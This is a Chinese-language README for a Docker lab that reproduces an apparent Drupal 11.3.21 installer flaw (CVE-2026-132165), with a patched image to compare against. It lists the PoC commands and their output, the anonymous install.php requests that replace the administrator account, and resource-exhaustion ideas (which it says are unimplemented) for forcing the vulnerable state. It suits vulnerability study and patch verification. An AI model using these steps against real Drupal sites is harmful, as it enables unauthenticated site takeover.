# Drupal 11.3.21 一键复现环境 —— CVE-2026-132165 / SA-CORE-2026-017（Fail2Install）

一条 `docker run -itdP` 起一个可复现的 Drupal 11.3.21 站点（Apache + PostgreSQL 单容器），
用来复现 **未认证的安装器重启 → 站点接管**。

同时附带一个补丁版（11.3.22）做对照：同一请求在补丁版上被拒绝。

---

## 1. 导入与校验

```bash
sha256sum -c drupal-11321.tar.sha256
docker load -i drupal-11321.tar

# 可选：补丁版对照
sha256sum -c drupal-11322.tar.sha256
docker load -i drupal-11322.tar
```

| 文件 | 大小 | SHA256 |
|---|---|---|
| `drupal-11321.tar` | 771 MB | `733517a6cb825070637bc39f2fd4d2aec59c85e396ba1f1ec811cd318485b809` |
| `drupal-11322.tar` | 743 MB | `84998f2999bdc3958fd88dc692fb69500bd1d7075eaf28dc7ac6fd0ad47c1d4b` |

---

## 2. 启动

```bash
# 漏洞版，直接复现模式（推荐）
docker run -itdP --name drupal-lab -e LAB_MODE=stuck yixuan/drupal:11.3.21

# 查端口（-P 每次重建都会变，必须现查）
docker port drupal-lab 80/tcp
```

**首次启动需要约 60–90 秒**：容器内要初始化 PostgreSQL 数据目录并安装整个 Drupal 站点。
`docker logs -f drupal-lab` 看到 `就绪：http://127.0.0.1/` 即可访问。

访问 `http://127.0.0.1:<端口>/` 应看到 `Welcome! | Drupal 11.3.21 Lab`。

### `LAB_MODE` 两个取值

| 值 | 含义 | 用途 |
|---|---|---|
| `clean`（默认） | 正常已安装站点，`install_task='done'` | **对照组**：`install.php` 拒绝重装 |
| `stuck` | 已安装但 `install_task='install_install_profile'` | **复现模式**：`install.php` 交出安装流程 |

运行中可随时切换，不用重启：

```bash
docker exec drupal-lab php /usr/local/bin/lab-state.php status   # 看当前状态
docker exec drupal-lab php /usr/local/bin/lab-state.php stuck    # 植入卡死状态
docker exec drupal-lab php /usr/local/bin/lab-state.php clean    # 恢复干净状态
```

---

## 3. 复现

```bash
# 漏洞版：期望 PASS
python3 poc/poc.py --target http://127.0.0.1:<端口>

# 补丁版：期望 PASS（表示补丁正确拒绝）
python3 poc/poc.py --target http://127.0.0.1:<补丁版端口> --patched
```

实测输出（漏洞版，退出码 0）：

```
=== [1] 匿名访问 /core/install.php（不带任何凭据） ===
HTTP 200
  页面: Configure site | Drupal ...

=== [2] 确认拿到 configure-site 表单（替换 user 1 的落点） ===
  → 匿名请求进入安装流程成功（漏洞前提成立）

=== [3] 提交 configure-site，把 user 1 换成 cve132165 ===
HTTP 302  Location=http://127.0.0.1:32783/

=== [4] 用新账号真的登录一次（断言证据，不看状态码） ===
登录 POST HTTP 303  Location=http://127.0.0.1:32783/user/1?check_logged_in=1
GET /user/1 HTTP 200  已登录=True

=== [5] 对照组：旧管理员 admin / admin 应当登不上 ===
旧账号登录 HTTP 200  被拒=True

REPRO_VERDICT: PASS 匿名把 user 1 换成 cve132165 并成功登录，旧口令失效
```

补丁版实测输出（退出码 0）：

```
[+] 补丁版正确拒绝重装（install_time 已记录 → 抛已安装）
REPRO_VERDICT: PASS 补丁版拒绝了同一请求：Drupal already installed
```

### 攻击做了什么

1. 匿名 `GET /core/install.php?langcode=en&profile=standard` —— 无 cookie、无凭据
2. 安装器判据失效，交出 `install_configure_form`
3. `POST` 该表单，`account[name]` 换成 `cve132165` —— **这一步写的正是 user 1**
4. 用新口令登录，拿到 user 1 的完整权限；原 `admin` 口令失效

---

## 4. 证据

| 文件 | 说明 |
|---|---|
| `poc.py` | 可执行 PoC，末行输出 `REPRO_VERDICT` |
| `captures/CVE-2026-132165.pcap` | dumpcap 真实抓包，76 包，含完整攻击链 |
| `captures/CVE-2026-132165.pcap.sha256` | 完整性校验（在 `captures/` 内执行 `sha256sum -c`） |
| `captures/transcript.txt` | 一次完整运行的原始输出 |

抓包里的 HTTP 事务（`tshark -r captures/CVE-2026-132165.pcap -Y http.request`）：

```
GET  /core/install.php?langcode=en&profile=standard
POST /core/install.php?langcode=en&profile=standard     ← 接管
GET  /user/login
POST /user/login                                        ← 新账号登录
GET  /user/1                                            ← 登录成功证据
GET  /user/login                                        ← 对照组，先取新表单
POST /user/login                                        ← 旧账号登录失败（对照组）
```

七条请求，与 `tshark -r captures/CVE-2026-132165.pcap -Y http.request` 的输出逐条一致。

---

## 5. 漏洞原理

安装器在 `/core/install.php` 启动时判断「这个站装没装过」。漏洞版
（`core/includes/install.core.inc`）的判断链有三个错误处理缺陷：

```php
// 1. 数据库校验失败 → database_verified=FALSE，但**不中断**
$install_state['database_verified'] = install_verify_database_settings($site_path);

if (!$install_state['database_verified']) {
  install_verify_database_ready();     // 2. 里面的异常被空 catch 吞掉
}
$task = install_verify_completed_task();   // 3. 这里也吞异常，$task 为 NULL
```

于是当数据库**临时连不上**时，安装器得到的是「数据库是好的、表还没建」这个结论 ——
而不是「我查不出来」。可用性故障就变成了安全边界的缺口。这正是 CISA 把它归为
**CWE-636 (Not Failing Securely)** 的原因。

补丁（11.3.22）修的正是这一点，核心是两处：

```php
// 校验失败要显式记为「配置的数据库校验失败」，并在 requirements 里报错
catch (InstallerException) {
  $install_state['configured_database_failed'] = TRUE;
}
// install_time 有值就直接认定已安装，不再往下走
if ($task === 'done' || (!empty($task) && \Drupal::state()->get('install_time'))) {
  throw new AlreadyInstalledException(...);
}
```

另外补丁还加了 `install_session_token`，把安装流程绑定到发起它的浏览器会话。

---

## 6. 诚实边界（请务必读这一节）

**这个镜像做了什么：** 精确还原了漏洞成立的**前提状态**（已安装但 `install_task≠done`），
并证明在该前提下，接管是**匿名的、可靠的、可重复的**。两个镜像的数据库状态完全一致，
只有代码版本不同，结论差异因此可以归因到补丁本身。

**这个镜像没有做：** **资源耗尽竞态** —— 也就是攻击者如何远程制造那个前提。
公开分析（Searchlight Cyber）的做法是三种资源极限：

- 打满 PostgreSQL 的 `max_connections`（默认 100），再精确释放一个，制造「失败/失败/成功」
- 或用 `POST /core/authorize.php` + `X-HTTP-Method-Override: GET` 高速制造
  `TIME_WAIT` 连接，耗尽临时端口使 `connect()` 报 `Cannot assign requested address`
- PHP-FPM 部署下靠 `pm.max_children=5` 打不满连接池，得走 TIME_WAIT 那条路

镜像的 `max_connections=100`（含 3 个超级用户保留）与 `MaxRequestWorkers 150`
就是按这个模型配的，**竞态理论可达，但 PoC 未实现，也未验证**。
把这一点说成「完整 RCE 链」是不诚实的。

**也没做：** 文章里那条 SQLite → `.php` 文件 → `__halt_compiler()` → PATH_INFO 绕过
`.htaccess` 的 RCE 路径。本镜像用 PostgreSQL 后端，走不了那条链。公告本身把
影响描述为「site takeover or remote code execution」，本 PoC 证明的是前者。

**状态会被攻击消耗掉：** 一次成功的接管会把 `install_task` 写成 `done`，
之后再打就失效了。要重跑，先 `docker exec ... lab-state.php stuck`。

**公开 PoC 的定位一致：** 参考实现
[abraxas/drupal-install-takeover](https://github.com/abraxas/drupal-install-takeover)
同样只演示预置状态下的接管，作者明确写了「A remote bug that creates that state was not shown」。

---

## 7. 镜像细节

| 项 | 值 |
|---|---|
| 基础镜像 | `drupal:11.3.21-apache` / `drupal:11.3.22-apache`（官方） |
| PHP | 8.4.27 |
| Web 服务器 | Apache 2.4.69，`mpm_prefork`，`MaxRequestWorkers 150` |
| 数据库 | PostgreSQL 17，`max_connections=100` |
| 体积 | 773 MB（漏洞版）/ 745 MB（补丁版） |

### 默认凭据

> **严禁暴露公网。** 口令是故意设弱的。

| 项 | 值 | 环境变量 |
|---|---|---|
| Drupal 管理员 | `admin` / `admin` | `DRUPAL_ADMIN_USER` / `DRUPAL_ADMIN_PASS` |
| 数据库名 | `drupal` | `DRUPAL_DB_NAME` |
| 数据库用户 | `drupal` / `drupal` | `DRUPAL_DB_USER` / `DRUPAL_DB_PASS` |

覆盖示例：

```bash
docker run -itdP -e LAB_MODE=stuck \
  -e DRUPAL_ADMIN_PASS='Gn8#kQ2!vL' yixuan/drupal:11.3.21
```

注意：`DRUPAL_ADMIN_*` 只在**首次安装**（数据目录为空）时生效，
已初始化过的容器改环境变量不会改口令。

### 已知现象（不是坏的）

- **首次启动 60–90 秒**才可用。站点安装是串行的，正常。
- `AH00558: Could not reliably determine the server's fully qualified domain name`
  —— Apache 的良性告警，不影响功能。
- 容器内 PostgreSQL 仅监听 `127.0.0.1`，外部访问不到，这是有意的。
- 镜像里**移除了 `libllvm19` 和 `libz3-4`**（省 158 MB），因此 PostgreSQL 的 JIT
  已强制关闭（`jit = off`）。建表、插入、聚合查询实测均正常；如果你需要 JIT，
  自己装回来并去掉该配置。
- 数据在容器内，**不挂卷删容器即丢数据**。要持久化：
  `docker run -itdP -v drupal-pgdata:/var/lib/postgresql/data yixuan/drupal:11.3.21`

### 容器内自检

```bash
docker exec drupal-lab php /usr/local/bin/lab-state.php status   # 安装状态
docker exec drupal-lab su postgres -c "psql -d drupal -tAc \
  'SELECT uid,name,mail FROM users_field_data WHERE uid=1'"      # user 1 是谁
docker exec drupal-lab su postgres -c "psql -d drupal -tAc \
  'SELECT count(*) FROM pg_stat_activity'"                       # 当前连接数
```

---

## 8. 参考

- [SA-CORE-2026-017](https://www.drupal.org/sa-core-2026-017) —— 官方公告
- [CVE-2026-132165](https://www.cve.org/CVERecord?id=CVE-2026-132165)
- [Fail2Install: Turning System Limits into Pre-Auth RCE in Drupal](https://www.searchlightcyber.com/) —— 资源耗尽竞态分析
- [abraxas/drupal-install-takeover](https://github.com/abraxas/drupal-install-takeover) —— 同类实验室复现
- [Securing the installer](https://www.drupal.org/docs/administering-a-drupal-site/security-in-drupal/securing-the-installer-installphp)

修复：升级到 **11.3.22 / 11.4.13 / 10.6.22**，或在 Web 服务器层封掉
`/core/install.php`（Nginx 用 `location ^~`，不要用 `=`，否则挡不住
`/core/install.php/foo` 这类 PATH_INFO 变体）。
